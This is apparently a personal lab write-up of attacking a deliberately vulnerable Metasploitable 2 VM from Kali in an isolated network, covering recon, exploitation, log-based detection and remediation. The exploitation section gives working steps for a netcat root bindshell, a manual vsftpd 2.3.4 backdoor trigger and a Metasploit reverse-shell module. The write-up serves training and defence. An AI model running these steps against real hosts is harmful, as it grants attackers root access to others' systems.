# Lab 01: Kali vs. Metasploitable 2

**Status:** ✅ Complete (recon → exploitation → detection → remediation)
**Date started:** 2026-11-30
**Attacker:** Kali Linux 2026.3 (lab NIC: 10.10.10.172)
**Target:** Metasploitable 2 (10.10.10.159)
**Network:** `lab` (isolated, no internet)

## Objective

Practice the full attack loop on a deliberately vulnerable host: recon → exploitation → finding the evidence on the target → remediation.

## Environment check

Before attacking, confirmed the target can't reach anything outside the lab.

| Test | Result |
|---|---|
| Metasploitable → internet | `Network is unreachable` |
| Kali → Metasploitable | Reachable (0% loss) |

![Isolation test](img/01-isolation-test-metasploitable.png)
![Kali reaches target](img/02-kali-ping-target.png)

## Phase 1: Recon ✅

```bash
sudo nmap 10.10.10.159                                   # quick: top 1,000 ports
sudo nmap -sV -sC -O -p- 10.10.10.159 -oN lab01-full-scan.txt   # full
```

Full output: [`scans/nmap-full-scan.txt`](scans/nmap-full-scan.txt)

**Summary:** 30 open TCP ports, Linux 2.6 kernel, nearly every service years out of date.

### My top 3 highest-risk services

| Port | Service | Why it's dangerous |
|---|---|---|
| 1524/tcp | bindshell ("Metasploitable root shell") | Unauthenticated root shell listening on the network: connect = root |
| 21/tcp | vsftpd 2.3.4 | This release was backdoored in 2011; also allows anonymous FTP login |
| 23/tcp | Telnet | Credentials and sessions sent in plaintext; sniffable on the network |

Note: Telnet is a real risk, but it's conditional (an attacker needs network position *and* a user logging in). The first two give immediate code execution.

### Other notable findings (future labs)

| Port | Service | Issue |
|---|---|---|
| 445 | Samba 3.0.20 | `usermap_script` remote code execution |
| 6667 | UnrealIRCd | Backdoored release |
| 3632 | distccd | Executes commands for anyone |
| 512–514 | rexec / rlogin / rsh | Legacy host-trust remote login |
| 8180 | Tomcat 5.5 | Default manager credentials |
| 2049 | NFS | Possibly exporting the filesystem |
| 25 | Postfix | SSLv2 with export-grade ciphers |
| 445 | SMB | Message signing disabled |

## Phase 2: Exploitation ✅

Gained root on the target **three independent ways**. Doing the backdoor by hand first, then with Metasploit, shows the tool isn't magic — it automates a manual technique.

### 2a. Bindshell on 1524 (zero effort)

An unauthenticated root shell left listening on the network (an `xinetd` service).

```bash
nc 10.10.10.159 1524
id        # uid=0(root)
```
![Bindshell root](img/03-bindshell-root.png)

### 2b. vsftpd 2.3.4 backdoor, by hand

vsftpd 2.3.4 shipped with a backdoor (2011 supply-chain compromise): any username ending in `:)` opens a root shell on port 6200.

```bash
# terminal 1 - trigger
nc 10.10.10.159 21
USER evil:)
PASS x
# terminal 2 - connect to the shell it spawned
nc 10.10.10.159 6200
id        # uid=0(root)
```
![vsftpd manual root](img/04-vsftpd-manual-root.png)

### 2c. Same backdoor via Metasploit

```
msfconsole -q
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 10.10.10.159
set LHOST 10.10.10.172
run
```
This module variant returns a **Meterpreter** session over a reverse connection (hence `LHOST`). `getuid` → root.

![Metasploit Meterpreter root](img/05-vsftpd-metasploit-root.png)

> Note: the vsftpd backdoor fires once per boot. Reboot the target (`virsh reboot metasploitable`) between attempts if a trigger fails.

## Phase 3: Detection (blue team) ✅

Logged back into the target as a normal admin and hunted for the evidence each attack left behind. Evidence files: [`scans/`](scans/).

### What each log source showed

**FTP log (`/var/log/vsftpd.log`)** — recorded the attacker *connecting* (bursts of `CONNECT` from 10.10.10.172, plus nmap's anonymous-FTP check with its default `IEUser@` password), but **never recorded the `:)` backdoor trigger or the fact that root was obtained.** Connection evidence only.

**Auth log (`/var/log/auth.log`)** — far richer:

| Activity | Evidence in auth.log |
|---|---|
| nmap scan | `SSH-1.5-Nmap-SSH1-Hostkey`, `SSH-1.5-NmapNSE_1.0` (tool named itself), rexec/rsh probe failures |
| SSH login | `POSSIBLE BREAK-IN ATTEMPT!` (no reverse DNS), `Failed password` then `Accepted password` |
| admin actions | every `sudo` command logged with the user's name (accountability trail) |

### Key finding: the worst attacks were the quietest

| Action | Gave root? | Logged in auth.log? |
|---|---|---|
| nmap scan | no | yes (loudly) |
| SSH login | no | yes (flagged) |
| bindshell (1524) | **yes** | **no** |
| vsftpd backdoor | **yes** | **no** |

The two attacks that produced **root** bypass PAM/authentication entirely (the bindshell is an `xinetd` service; the backdoor spawns a shell directly), so they leave almost nothing in authentication logs. **Authentication logging catches front-door access; it is blind to backdoors.** Detecting those requires process monitoring, network detection, or file-integrity monitoring — the case for a SIEM plus endpoint/network telemetry.

## Phase 4: Remediation ✅

| Finding | Fix |
|---|---|
| Root bindshell on 1524 | Remove the `xinetd` service; it should never exist |
| vsftpd 2.3.4 backdoor | Patch/upgrade vsftpd; never run software from an unverified supply chain; disable anonymous FTP |
| Telnet, rexec/rlogin/rsh (23, 512–514) | Disable entirely; use SSH with key auth |
| Legacy SSH algorithms (ssh-rsa/dss, weak KEX) | Upgrade OpenSSH; disable weak host-key, KEX and cipher algorithms |
| Unauthenticated/legacy services (distcc, UnrealIRCd, Tomcat defaults, NFS, SMB signing off) | Patch, require auth, restrict exposure, enable SMB signing |
| Weak detection | Ship logs to a SIEM; add host/network telemetry to catch auth-bypassing backdoors |
| Flat, exposed services | Network segmentation and firewalling so services aren't world-reachable |

## Lessons learned

- Version numbers from `-sV` are the bridge between a scan and known exploits.
- `-oN` to save scans from the start; reproducing results later is a pain.
- A tool (Metasploit) only automates a technique you can do by hand; doing it manually first builds real understanding.
- **A single log source is never enough.** The FTP log saw connections but missed the compromise; auth.log saw the scan and SSH but missed the root shells.
- **The most damaging activity is often the quietest.** Backdoors that bypass authentication need detection beyond log review (process/network/file-integrity monitoring, i.e. a SIEM + telemetry).
- Volatile evidence (running shells, listening backdoor ports) disappears on reboot/session close — another reason to centralize logging as events happen.
- Connecting to legacy hosts means re-enabling weak crypto on the client, which is itself a finding about the target.
